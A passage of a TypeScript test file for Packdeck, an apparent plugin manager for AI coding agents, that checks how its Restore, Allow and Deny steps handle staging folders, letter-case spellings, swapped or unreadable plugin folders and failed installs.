    // A stand-in for restore's route check that answers as told and, like it, reports each place as it saw it.
    const allows = (slug: string, place?: string, seen?: { places?: Map<string, (fs.BigIntStats | "absent")[]> }) => {
      const places = [path.join(plugins, slug), ...(place === undefined ? [] : [path.resolve(place)])];
      for (const where of places) {
        let sight: fs.BigIntStats | "absent";
        try {
          sight = lstat(where, { bigint: true, throwIfNoEntry: false }) ?? "absent";
        } catch {
          sight = "absent";
        }
        seen?.places?.set(where, [...(seen.places.get(where) ?? []), sight]);
      }
      checks += 1;
      const plain = !refused(checks);
      events.push({ op: "look", places, plain });
      return plain ? null : "link";
    };
    trace = events;
    let notices: string[];
    try {
      notices = writeProfilePlugins(homes.packdeck, [], inventory, new Map(), { allows, absent: () => false, skipped });
    } finally {
      trace = null;
    }
    return { events, skipped, checks, notices };
  };
  const healthy = runWith(() => false, false);
  assert.equal(everyEffectIsLookedAt(healthy.events, within), true, JSON.stringify(healthy.events));
  assert.deepEqual(healthy.skipped, []);
  const finished = pluginTree(plugin);
  assert.ok(!finished.some((entry) => entry.startsWith("codex-mcp.json")), "the healthy run took the tool server out");
  assert.ok(healthy.events.some((event) => event.op === "read" && event.handle), "the healthy run read bytes from a handle it opened");
  assert.ok(healthy.events.some((event) => event.op === "change" && event.places.some((place) => place.startsWith(plugin + path.sep))), "the healthy run changed the plugin");
  let partial = 0;
  let leftover = 0;
  for (let index = 1; index <= healthy.checks; index += 1) {
    for (const lasts of [false, true]) {
      const run = runWith((at) => (lasts ? at >= index : at === index), true);
      const where = `check ${index}${lasts ? " and after" : " alone"}: ${JSON.stringify(run.events)}`;
      const refusal = run.events.findIndex((event) => event.op === "look" && !event.plain);
      assert.ok(refusal >= 0, where);
      assert.equal(everyEffectIsLookedAt(run.events, within), true, where);
      assert.ok(run.skipped.some((line) => line.startsWith("pd-work (")), where);
      if (lasts) assert.ok(!run.events.slice(refusal).some((event) => event.op !== "look"), `nothing follows a lasting refusal; ${where}`);
      // A refusal after the first change names what was already changed apart from what was not, and, having refused what
      // it found, says whether a later Restore can finish the plugin is not known rather than promising it.
      const told = run.skipped.find((line) => /Packdeck had already (?:removed|replaced|wrote|written) .* in it/.test(line));
      if (told !== undefined) {
        partial += 1;
        assert.ok(told.includes("whether a later Restore can finish the plugin is not known until that Restore checks it"), `${told}; ${where}`);
        assert.ok(!told.includes("so a later Restore can finish it"), `${told}; ${where}`);
      }
      // The next Restore, unrefused, finishes the plugin from wherever this one stopped.
      const retry = runWith(() => false, false);
      assert.deepEqual(retry.skipped, [], where);
      // A file a lasting refusal kept Restore from recording or removing is left, and named, by the next Restore.
      const left = (entry: string) => {
        const file = entry.split("=")[0].split(path.sep).join("/");
        return file.endsWith(".restore") && retry.notices.some((line) => line.includes(" Restore left ") && line.includes(file));
      };
      const now = pluginTree(plugin);
      assert.deepEqual(now.filter((entry) => !entry.endsWith("/") && !left(entry)), finished.filter((entry) => !entry.endsWith("/")), `the next restore finished the plugin; ${where}`);
      if (now.some(left)) leftover += 1;
    }
  }
  assert.ok(partial > 0, "a refusal came after Restore had changed part of the plugin");
  assert.ok(leftover > 0, "a refusal left a file Restore made and could not record, and the next Restore finished around it");
});

// Source: docs/plugin-parts.md, Parts and Restore: whatever is at a generated plugin's staging name is named as kept and unchecked,
// never read as a copy agents load nor counted as one to remove, while an agent's own copy under a name of that form is
// still read.
test("staging names in the generated plugins are kept rows in Deny and Parts, never copies to remove", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const staging = `${plugin}.next`;
  // Codex's cache holds a copy of the same plugin under a folder of the staging name's form.
  const cached = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work.next", "1.0.0");
  fs.cpSync(plugin, cached, { recursive: true });
  const effects = (engine.denyPart(part.id) as { effects: string[] }).effects;
  // Deny's write replaces any staging folder, so the staging name is made after it: a link to a plain copy of the plugin
  // with the tool server, so reading it would find that server active.
  const elsewhere = path.join(path.dirname(homes.packdeck), "staging-elsewhere");
  fs.cpSync(cached, elsewhere, { recursive: true });
  fs.symlinkSync(elsewhere, staging, "junction");
  const stagingId = "the name a write builds a generated plugin under before putting it in place";
  const kept = (where: string) => `${where} is ${stagingId}; Packdeck kept what is there as it is and did not check it, so it may still hold hooks or tool servers`;
  // Every place Parts and the audit list or open is recorded, to show the staging name is never read as a copy.
  const touched: string[] = [];
  for (const name of ["opendirSync", "readdirSync", "openSync", "readFileSync"] as const) {
    const original = fs[name] as (...args: unknown[]) => unknown;
    t.mock.method(fs, name, (...args: unknown[]) => (typeof args[0] === "number" || touched.push(path.resolve(String(args[0]))), original(...args)));
  }
  const under = (place: string, folder: string) => place === folder || place.startsWith(folder + path.sep);
  const views = [engine.parts(), engine.parts("Work")];
  const lines = activeCopies(homes.packdeck, homes, loadApprovals(homes.packdeck)).map(activeLine);
  assert.deepEqual(touched.filter((place) => [staging, elsewhere].some((folder) => under(place, folder))), []);
  assert.ok(touched.some((place) => under(place, cached)), touched.join(String.fromCharCode(10)));
  assert.ok(lines.includes(kept(staging)), lines.join(String.fromCharCode(10)));
  assert.deepEqual(lines.filter((line) => line.includes(staging) && line !== kept(staging)), []);
  assert.ok(effects.some((line) => line.includes(cached) && line.includes("remove that copy")), effects.join(String.fromCharCode(10)));
  for (const rows of views) {
    const listed = rows as { id: string; kind: string; status?: string; activeIn?: string[]; keptIn?: string[] }[];
    assert.deepEqual(listed.filter((row) => row.kind === "kept").map(({ id, status, keptIn }) => ({ id, status, keptIn })), [{ id: stagingId, status: "kept", keptIn: [staging] }]);
    const activeIn = listed.flatMap((row) => (row.status === "still-active" ? row.activeIn ?? [] : []));
    assert.deepEqual(activeIn.filter((where) => where.startsWith(staging) || where.startsWith(elsewhere)), []);
    assert.ok(activeIn.some((where) => where.startsWith(cached)), activeIn.join(String.fromCharCode(10)));
  }
});

// Source: the round 86 review of the audit's kept names. The name earlier versions of Packdeck moved a replaced plugin aside
// to is no copy agents load: whatever is there is named as kept and unchecked, never audited as a copy to remove.
test("the aside name earlier versions used is a kept row, never a copy to remove", (t) => {
  const { homes, engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const previous = `${plugin}.previous`;
  fs.cpSync(plugin, previous, { recursive: true });
  const id = "the name earlier versions of Packdeck moved a replaced generated plugin aside to";
  const lines = activeCopies(homes.packdeck, homes, loadApprovals(homes.packdeck)).map(activeLine);
  assert.deepEqual(lines.filter((line) => line.includes(previous)), [`${previous} is ${id}; Packdeck kept what is there as it is and did not check it, so it may still hold hooks or tool servers`]);
  const listed = engine.parts("Work") as { id: string; kind: string; status?: string; activeIn?: string[]; keptIn?: string[] }[];
  assert.deepEqual(listed.filter((row) => row.kind === "kept").map(({ id, keptIn }) => ({ id, keptIn })), [{ id, keptIn: [previous] }]);
  assert.deepEqual(listed.flatMap((row) => (row.status === "still-active" ? row.activeIn ?? [] : [])).filter((where) => where.startsWith(previous)), []);
});

// Source: the round 86 review of the audit's alias advice. Two spellings name one folder only when the volume shows the
// same folder for both; they name different folders when it shows two, or nothing at one; and they are unchecked when a
// look fails or gives no file identity, so neither answer is taken from a look that cannot tell.
test("two spellings of a folder are the same, different or unchecked", (t) => {
  const root = plainFolder("packdeck-spelling-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const one = path.join(root, "one");
  const other = path.join(root, "other");
  fs.mkdirSync(one);
  fs.mkdirSync(other);
  assert.equal(folderSpelling(one, one), "same");
  if (process.platform === "win32") assert.equal(folderSpelling(path.join(root, "ONE"), one), "same");
  assert.equal(folderSpelling(one, other), "different");
  assert.equal(folderSpelling(path.join(root, "none"), one), "different");
  const lstat = fs.lstatSync;
  const answers = new Map<string, () => unknown>();
  t.mock.method(fs, "lstatSync", (file: fs.PathLike, ...rest: []) => answers.get(path.resolve(String(file)))?.() ?? lstat(file, ...rest));
  answers.set(other, () => {
    throw Object.assign(new Error(`EACCES: permission denied, lstat '${other}'`), { code: "EACCES" });
  });
  assert.equal(folderSpelling(one, other), "unchecked", "a look that fails");
  answers.clear();
  for (const place of [one, other]) answers.set(place, () => Object.assign(Object.create(Object.getPrototypeOf(lstat(place, { bigint: true }))), lstat(place, { bigint: true }), { ino: 0n }));
  assert.equal(folderSpelling(one, other), "unchecked", "two looks with no file identity are not the same folder");
});

// The two ways a look at the writer's lowercase spelling leaves it uncompared with an entry spelled otherwise: the look
// fails, or the volume gives no file identity (an inode of 0) to compare, so the entry's own look stands in for it.
const UNCOMPARED = {
  "the look fails": (_spelled: string, _lstat: typeof fs.lstatSync) => (written: string) => {
    throw Object.assign(new Error(`EACCES: permission denied, lstat '${written}'`), { code: "EACCES" });
  },
  "the look gives no file identity": (spelled: string, lstat: typeof fs.lstatSync) => (_written: string) => {
    const own = lstat(spelled, { bigint: true });
    return Object.assign(Object.create(Object.getPrototypeOf(own)), own, { ino: 0n });
  },
} as const;
const leaveUncompared = (t: TestContext, how: keyof typeof UNCOMPARED, spelled: string) => {
  const written = path.join(path.dirname(spelled), path.basename(spelled).toLowerCase());
  const lstat = fs.lstatSync;
  const answer = UNCOMPARED[how](spelled, lstat);
  t.mock.method(fs, "lstatSync", (file: fs.PathLike, ...rest: []) => (path.resolve(String(file)) === written ? answer(written) : lstat(file, ...rest)));
};

// Source: docs/plugin-parts.md, Parts and Restore: a name Packdeck cannot compare with the staging name it writes is named as kept and
// unchecked, never audited as a copy or given removal advice.
for (const how of Object.keys(UNCOMPARED) as (keyof typeof UNCOMPARED)[]) test(`a staging-form name Packdeck cannot compare with its own spelling is kept as unchecked when ${how}`, (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugins = path.join(homes.packdeck, "generated", "marketplace", "plugins");
  const spelled = path.join(plugins, "PD-Work.Next");
  // Deny's own write clears whatever is at the staging name, so the copy under it is made after Deny.
  engine.denyPart(part.id);
  fs.cpSync(path.join(plugins, "pd-work"), spelled, { recursive: true });
  leaveUncompared(t, how, spelled);
  const id = "the name a write builds a generated plugin under before putting it in place";
  const lines = activeCopies(homes.packdeck, homes, loadApprovals(homes.packdeck)).filter((item) => item.where.toLowerCase().startsWith(spelled.toLowerCase())).map(activeLine);
  assert.deepEqual(lines, [`${spelled} may be ${id}, which Packdeck could not check; Packdeck kept what is there as it is and did not check it, so it may still hold hooks or tool servers`]);
  for (const rows of [engine.parts(), engine.parts("Work")]) {
    const listed = rows as { id: string; kind: string; status?: string; activeIn?: string[]; keptIn?: string[]; unchecked?: boolean }[];
    assert.deepEqual(listed.filter((row) => row.kind === "kept"), [{ id, kind: "kept", status: "kept", keptIn: [spelled], unchecked: true }]);
    assert.deepEqual(listed.flatMap((row) => (row.status === "still-active" ? row.activeIn ?? [] : [])).filter((where) => where.toLowerCase().startsWith(spelled.toLowerCase())), []);
  }
});

// Source: docs/plugin-parts.md, Allow: a kept staging name is no agent copy, so it holds no yes back after a failed Allow even
// when the two audits made after the failure, one with the new yes and one without it, see it differently.
test("a kept name observed differently by the two audits of a failed Allow holds no yes back", (t) => {
  let failing = false;
  const { homes, engine, notes } = withRunner(t, (_homes, agent) => {
    if (agent === "claude" && failing) {
      failing = false;
      throw new Error("an agent command is still running");
    }
  });
  const part = notes();
  // A name of the staging form for a plugin Packdeck does not write now, so no write in this test reaches it.
  const spelled = path.join(homes.packdeck, "generated", "marketplace", "plugins", "PD-Other.Next");
  fs.mkdirSync(spelled, { recursive: true });
  // Each look at the lowercase spelling alternates between failing and the volume's own answer, so two audits in a row
  // never see the name the same way: unchecked in one, and in the other kept as compared or not one of these names.
  const written = path.join(path.dirname(spelled), "pd-other.next");
  const lstat = fs.lstatSync;
  let looks = 0;
  t.mock.method(fs, "lstatSync", (file: fs.PathLike, ...rest: []) => {
    if (path.resolve(String(file)) !== written || looks++ % 2 === 1) return lstat(file, ...rest);
    throw Object.assign(new Error(`EACCES: permission denied, lstat '${written}'`), { code: "EACCES" });
  });
  failing = true;
  assert.throws(() => engine.allowPart(part.id, part.hash), (error: Error) => {
    assert.match(error.message, /an agent command is still running/);
    assert.ok(!error.message.includes("the yes stays recorded"), error.message);
    return true;
  });
  assert.ok(looks >= 2, `the lowercase spelling was looked at ${looks} times`);
  assert.equal(notes().status, "needs-yes");
});

// Source: docs/plugin-parts.md, Allow and Restore: a kept name whose spelling could not be compared is no copy Packdeck could not read,
// so it holds no yes back after a failed Allow and Restore names it as kept, not as a copy it could not check.
test("an uncompared staging-form name neither holds a failed yes back nor reads as an unchecked copy on Restore", (t) => {
  let failing = false;
  const { homes, engine, notes } = withRunner(t, (_homes, agent) => {
    if (agent === "claude" && failing) {
      failing = false;
      throw new Error("an agent command is still running");
    }
  });
  const part = notes();
  // A name of the staging form for a plugin Packdeck does not write now, so no write in this test reaches it.
  const spelled = path.join(homes.packdeck, "generated", "marketplace", "plugins", "PD-Other.Next");
  fs.mkdirSync(spelled, { recursive: true });
  leaveUncompared(t, "the look fails", spelled);
  const line = `${spelled} may be the name a write builds a generated plugin under before putting it in place, which Packdeck could not check; Packdeck kept what is there as it is and did not check it, so it may still hold hooks or tool servers`;
  failing = true;
  assert.throws(() => engine.allowPart(part.id, part.hash), (error: Error) => {
    assert.match(error.message, /an agent command is still running/);
    assert.ok(!error.message.includes("the yes stays recorded"), error.message);
    return true;
  });
  assert.equal(notes().status, "needs-yes");
  const effects = engine.restore();
  assert.ok(effects.includes(line), effects.join(String.fromCharCode(10)));
  assert.deepEqual(effects.filter((item) => item.includes(spelled) && item !== line), []);
});

// Source: docs/plugin-parts.md, Parts: a staging name is kept in any spelling the volume treats as that name.
test("a staging name spelled in other letter case is kept where the volume treats it as the same name", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugins = path.join(homes.packdeck, "generated", "marketplace", "plugins");
  const spelled = path.join(plugins, "PD-Work.Next");
  // Deny's own write clears whatever is at the staging name, so the copy under it is made after Deny.
  engine.denyPart(part.id);
  fs.cpSync(path.join(plugins, "pd-work"), spelled, { recursive: true });
  if (!fs.existsSync(path.join(plugins, "pd-work.next"))) {
    t.skip("this volume tells letter case apart, so the writer never reaches that spelling");
    return;
  }
  const effects = activeCopies(homes.packdeck, homes, loadApprovals(homes.packdeck)).map(activeLine);
  const line = `${spelled} is the name a write builds a generated plugin under before putting it in place; Packdeck kept what is there as it is and did not check it, so it may still hold hooks or tool servers`;
  assert.deepEqual(effects.filter((item) => item.toLowerCase().includes(spelled.toLowerCase())), [line]);
  for (const rows of [engine.parts(), engine.parts("Work")]) {
    const listed = rows as { kind: string; status?: string; activeIn?: string[]; keptIn?: string[] }[];
    assert.deepEqual(listed.filter((row) => row.kind === "kept").map((row) => row.keptIn), [[spelled]]);
    assert.deepEqual(listed.flatMap((row) => (row.status === "still-active" ? row.activeIn ?? [] : [])).filter((where) => where.toLowerCase().startsWith(spelled.toLowerCase())), []);
  }
});

// Source: review of restore's notices. A failure after the generated plugins are rewritten, here an unreadable
// quarantine journal, keeps restore's notices beside its own error for the CLI and the desktop.
test("restore keeps its notices beside a failure after the plugins are rewritten", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  fs.writeFileSync(path.join(plugin, "keep.txt"), "not Packdeck's");
  fs.mkdirSync(path.join(homes.packdeck, "disabled"), { recursive: true });
  fs.writeFileSync(path.join(homes.packdeck, "disabled", "manifest.json"), "{ not json");
  assert.throws(() => engine.restore(), (error: Error) => error instanceof SyntaxError && error.message.includes("pd-work (the folder at its name does not match Packdeck's record of the plugin it published there)"));
});

// Source: the captain's choice on restore's final source check: the identity compared at the last look of the plugin's
// route is the one that same look observed, so a different plain folder already there at that look is refused.
test.skip("restore sends Antigravity nothing when the plugin's closing route look finds a different plain folder than the one read", (t) => {
  const run = (swapAt: number | null) => {
    const root = plainFolder("packdeck-plugin-parts-");
    t.after(() => fs.rmSync(root, { recursive: true, force: true }));
    const kit = path.join(root, "kit");
    fs.cpSync(toolkit, kit, { recursive: true });
    fs.mkdirSync(path.join(kit, "skills", "releasing"), { recursive: true });
    fs.writeFileSync(path.join(kit, "skills", "releasing", "SKILL.md"), releaseSkill);
    const homes = defaultHomes(root);
    const installs: string[] = [];
    let tamper = false;
    const runner: CommandRunner = {
      run: (agent, args) => {
        if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
          installs.push(args[2]);
          const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
          fs.rmSync(copy, { recursive: true, force: true });
          fs.cpSync(args[2], copy, { recursive: true });
          const agentFile = path.join(copy, "skills", "releasing", "SKILL.md");
          if (tamper) fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
        }
        return success;
      },
    };
    const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
    const pack = engine.add(kit);
    engine.createProfile("Work");
    engine.addToProfile("Work", pack.id);
    tamper = true;
    engine.on("Work");
    tamper = false;
    installs.length = 0;
    const published = path.resolve(path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work"));
    const lstat = fs.lstatSync;
    let calls = 0;
    fs.lstatSync = ((file: fs.PathLike, ...rest: unknown[]) => {
      if (path.resolve(String(file)) === published && (new Error().stack ?? "").includes("sourceIdentityProblem")) {
        calls += 1;
        if (calls === swapAt) {
          // The same files in a folder of its own: only its identity differs.
          fs.renameSync(published, `${published}-old`);
          fs.cpSync(`${published}-old`, published, { recursive: true });
        }
      }
      return (lstat as (...args: unknown[]) => unknown)(file, ...rest);
    }) as typeof fs.lstatSync;
    let lines: string[] = [];
    try {
      lines = engine.restore();
    } finally {
      fs.lstatSync = lstat;
    }
    return { installs, calls, lines };
  };
  const plain = run(null);
  assert.equal(plain.installs.length, 1, "an unchanged plugin is installed");
  assert.ok(plain.calls >= 1, "the closing look of the plugin's leaf was observed");
  const swapped = run(plain.calls);
  assert.equal(swapped.installs.length, 0, swapped.lines.join(String.fromCharCode(10)));
  assert.ok(swapped.lines.some((line) => line.includes("was replaced after it was read")), swapped.lines.join(String.fromCharCode(10)));
});

// A copy Restore cannot inspect must be reported without reading through it.
test("restore reads nothing from an Antigravity copy it cannot inspect", (t) => {
  const { homes, engine, plugin } = withRunner(t, () => {});
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  fs.cpSync(plugin, copy, { recursive: true });
  const reads: string[] = [];
  const read = fs.readFileSync;
  const lstat = fs.lstatSync;
  t.mock.method(fs, "readFileSync", (...args: Parameters<typeof fs.readFileSync>) => {
    if (String(args[0]).startsWith(`${copy}${path.sep}`)) reads.push(String(args[0]));
    return read(...args);
  });
  t.mock.method(fs, "lstatSync", (...args: Parameters<typeof fs.lstatSync>) => {
    if (path.resolve(String(args[0])) === copy) throw Object.assign(new Error("permission denied"), { code: "EACCES" });
    return lstat(...args);
  });
  const lines = engine.restore();
  assert.deepEqual(reads, []);
  assert.ok(lines.some((line) => line.includes(copy) && line.includes("could not be checked")), lines.join("\n"));
});

// Source: the captain's choice on restore's final source check, applied to the advice: a different plain folder at the
// plugin's closing look withholds both the install command and the general reinstall advice.
test.skip("restore withholds reinstall advice when the plugin's closing look finds a different plain folder", (t) => {
  const run = (swapAt: number | null) => {
    const root = plainFolder("packdeck-plugin-parts-");
    t.after(() => fs.rmSync(root, { recursive: true, force: true }));
    const kit = path.join(root, "kit");
    fs.cpSync(toolkit, kit, { recursive: true });
    fs.mkdirSync(path.join(kit, "skills", "releasing"), { recursive: true });
    fs.writeFileSync(path.join(kit, "skills", "releasing", "SKILL.md"), releaseSkill);
    const homes = defaultHomes(root);
    const runner: CommandRunner = {
      run: (agent, args) => {
        if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
          const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
          fs.rmSync(copy, { recursive: true, force: true });
          fs.cpSync(args[2], copy, { recursive: true });
          const agentFile = path.join(copy, "skills", "releasing", "SKILL.md");
          fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
        }
        return success;
      },
    };
    const installer = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
    const pack = installer.add(kit);
    installer.createProfile("Work");
    installer.addToProfile("Work", pack.id);
    installer.on("Work");
    const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
    const published = path.resolve(path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work"));
    const lstat = fs.lstatSync;
    let calls = 0;
    fs.lstatSync = ((file: fs.PathLike, ...rest: unknown[]) => {
      if (path.resolve(String(file)) === published && (new Error().stack ?? "").includes("sourceStill")) {
        calls += 1;
        if (calls === swapAt) {
          // The same files in a folder of its own: only its identity differs.
          fs.renameSync(published, `${published}-old`);
          fs.cpSync(`${published}-old`, published, { recursive: true });
        }
      }
      return (lstat as (...args: unknown[]) => unknown)(file, ...rest);
    }) as typeof fs.lstatSync;
    let lines: string[] = [];
    try {
      lines = engine.restore();
    } finally {
      fs.lstatSync = lstat;
    }
    return { calls, lines, published };
  };
  const command = (lines: string[], published: string) => lines.some((line) => line.includes(`run agy plugin install ${published}`));
  const general = (lines: string[]) => lines.some((line) => line.includes("reinstall the plugin there"));
  const plain = run(null);
  assert.ok(plain.calls >= 1, "the closing look of the plugin's leaf was observed");
  assert.ok(command(plain.lines, plain.published) && general(plain.lines), plain.lines.join(String.fromCharCode(10)));
  const swapped = run(plain.calls);
  assert.ok(!command(swapped.lines, swapped.published), swapped.lines.join(String.fromCharCode(10)));
  assert.ok(!general(swapped.lines), swapped.lines.join(String.fromCharCode(10)));
});

// Source: the same review, Restore's reinstall: an install that failed is said beside a copy found missing after it.
test.skip("restore reports a failed install beside the copy it finds missing afterwards", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.mkdirSync(path.join(kit, "skills", "releasing"), { recursive: true });
  fs.writeFileSync(path.join(kit, "skills", "releasing", "SKILL.md"), releaseSkill);
  const homes = defaultHomes(root);
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  let restoring = false;
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
        fs.rmSync(copy, { recursive: true, force: true });
        if (restoring) return { code: 1, stdout: "", stderr: "agy could not install" };
        fs.cpSync(args[2], copy, { recursive: true });
        const agentFile = path.join(copy, "skills", "releasing", "SKILL.md");
        fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  restoring = true;
  const lines = engine.restore();
  const text = lines.join(String.fromCharCode(10));
  assert.ok(lines.some((line) => line.includes("did not replace its copy") && line.includes("agy could not install")), text);
  assert.ok(lines.some((line) => line.includes("is not there after its install")), text);
});

// Source: review of restore's install notices: the failed install is kept beside a later failure, which stays the reason.
test.skip("restore keeps a failed install notice beside a later error", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.mkdirSync(path.join(kit, "skills", "releasing"), { recursive: true });
  fs.writeFileSync(path.join(kit, "skills", "releasing", "SKILL.md"), releaseSkill);
  const homes = defaultHomes(root);
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  let restoring = false;
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
        fs.rmSync(copy, { recursive: true, force: true });
        if (restoring) return { code: 1, stdout: "", stderr: "agy could not install" };
        fs.cpSync(args[2], copy, { recursive: true });
        const agentFile = path.join(copy, "skills", "releasing", "SKILL.md");
        fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  restoring = true;
  const rename = fs.renameSync;
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    if (restoring && String(to).endsWith("state.json")) throw new Error("the state file could not be saved");
    return rename(from, to);
  });
  let message = "";
  try {
    engine.restore();
  } catch (error) {
    message = error instanceof Error ? error.message : String(error);
  }
  const primary = message.indexOf("the state file could not be saved");
  assert.ok(primary >= 0, message);
  assert.ok(message.indexOf("agy could not install") > primary, message);
  assert.ok(message.indexOf("is not there after its install") > primary, message);
});

// A write failure keeps its own message when the staging cleanup fails too, with the cleanup result beside it.
test("a failed write and a failed cleanup are both named", (t) => {
  const { engine, notes } = withRunner(t, () => {});
  const part = notes();
  const open = fs.openSync;
  const remove = fs.rmSync;
  let failed = false;
  t.mock.method(fs, "openSync", (file: fs.PathLike, ...rest: unknown[]) => {
    if (String(file).endsWith(path.join("pd-work.next", ".codex-plugin", "plugin.json"))) {
      failed = true;
      throw Object.assign(new Error("disk is full"), { code: "ENOSPC" });
    }
    return (open as (...args: unknown[]) => unknown)(file, ...rest);
  });
  t.mock.method(fs, "rmSync", (file: fs.PathLike, ...rest: unknown[]) => {
    if (failed && String(file).endsWith("pd-work.next")) throw Object.assign(new Error("busy"), { code: "EBUSY" });
    return (remove as (...args: unknown[]) => unknown)(file, ...rest);
  });
  let message = "";
  try {
    engine.allowPart(part.id, part.hash);
  } catch (error) {
    message = (error as Error).message;
  }
  assert.ok(failed);
  assert.ok(message.includes("disk is full") && message.includes("its staging folder could not be cleaned: busy"), message);
});

// Source: the choice that Restore leaves a folder alone unless it can verify it is the one it published. Here the plugin
// folder is deleted and another made at its name just before Restore opens it to hold it, so the folder opened is not the
// one its look saw, though a volume such as Linux ext4 can give it the same number: it is left as it is and named.
test("restore leaves a folder made at the plugin's name just before it is held", (t) => {
  const { engine, notes, plugin } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  let swapped = false;
  const open = fs.openSync;
  t.mock.method(fs, "openSync", (file: fs.PathLike, flags: unknown, ...rest: unknown[]) => {
    const reads = typeof flags === "number" && (flags & (fs.constants.O_WRONLY | fs.constants.O_RDWR | fs.constants.O_CREAT)) === 0;
    if (!swapped && reads && path.resolve(String(file)) === plugin) {
      swapped = true;
      fs.rmSync(plugin, { recursive: true, force: true });
      fs.mkdirSync(plugin);
      fs.writeFileSync(path.join(plugin, "keep.txt"), "not Packdeck's");
    }
    return (open as (...args: unknown[]) => number)(file, flags, ...rest);
  });
  const lines = engine.restore();
  assert.ok(swapped);
  assert.deepEqual(fs.readdirSync(plugin), ["keep.txt"], "the folder made there was left as it is");
  assert.ok(lines.some((line) => line.includes("pd-work (the folder at its name could not be held open as the one Packdeck looked at)")), lines.join(String.fromCharCode(10)));
});

// Source: the choice that Restore moves or removes a plugin folder only once it can verify it. A plugin folder holding a
// file Packdeck did not write there does not match Packdeck's record of what it published, so it is left at its name
// whole and restore says it may still hold a tool server, without advice to remove it.
test("restore leaves a plugin that does not match Packdeck's record of what it published at its name", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  fs.writeFileSync(path.join(plugin, "keep.txt"), "not Packdeck's");
  const before = (fs.readdirSync(plugin, { recursive: true }) as string[]).sort();
  const lines = engine.restore();
  assert.deepEqual((fs.readdirSync(plugin, { recursive: true }) as string[]).sort(), before, "the plugin folder was not changed");
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("does not match Packdeck's record of the plugin it published there") && line.includes("may still hold hooks or tool servers")), lines.join(String.fromCharCode(10)));
  assert.ok(lines.some((line) => line.includes(path.join(plugin, "codex-mcp.json")) && line.includes("Packdeck left that generated plugin as it is")), lines.join(String.fromCharCode(10)));
  assert.ok(!lines.some((line) => line.includes(plugin) && /\bremove\b/.test(line)), lines.join(String.fromCharCode(10)));
});

// Source: the same choice. A plugin with no record of what Packdeck published there, such as one written before Packdeck
// kept that record, cannot be verified, so it is left at its name whole and named, with no advice to remove it.
test("restore leaves a plugin with no record of what Packdeck published there at its name", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  fs.rmSync(path.join(homes.packdeck, "generated", "published", "pd-work.json"));
  const before = (fs.readdirSync(plugin, { recursive: true }) as string[]).sort();
  const lines = engine.restore();
  assert.deepEqual((fs.readdirSync(plugin, { recursive: true }) as string[]).sort(), before, "the plugin folder was not changed");
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("does not match Packdeck's record of the plugin it published there")), lines.join(String.fromCharCode(10)));
  assert.ok(lines.some((line) => line.includes(path.join(plugin, "codex-mcp.json")) && line.includes("Packdeck left that generated plugin as it is")), lines.join(String.fromCharCode(10)));
  assert.ok(!lines.some((line) => line.includes(plugin) && /\bremove\b/.test(line)), lines.join(String.fromCharCode(10)));
});

// A missing leaf below a link is not a plugin that was never written: restore names it as not rewritten.
test("restore names a generated plugin whose folder above is a link instead of calling its missing leaf absent", (t) => {
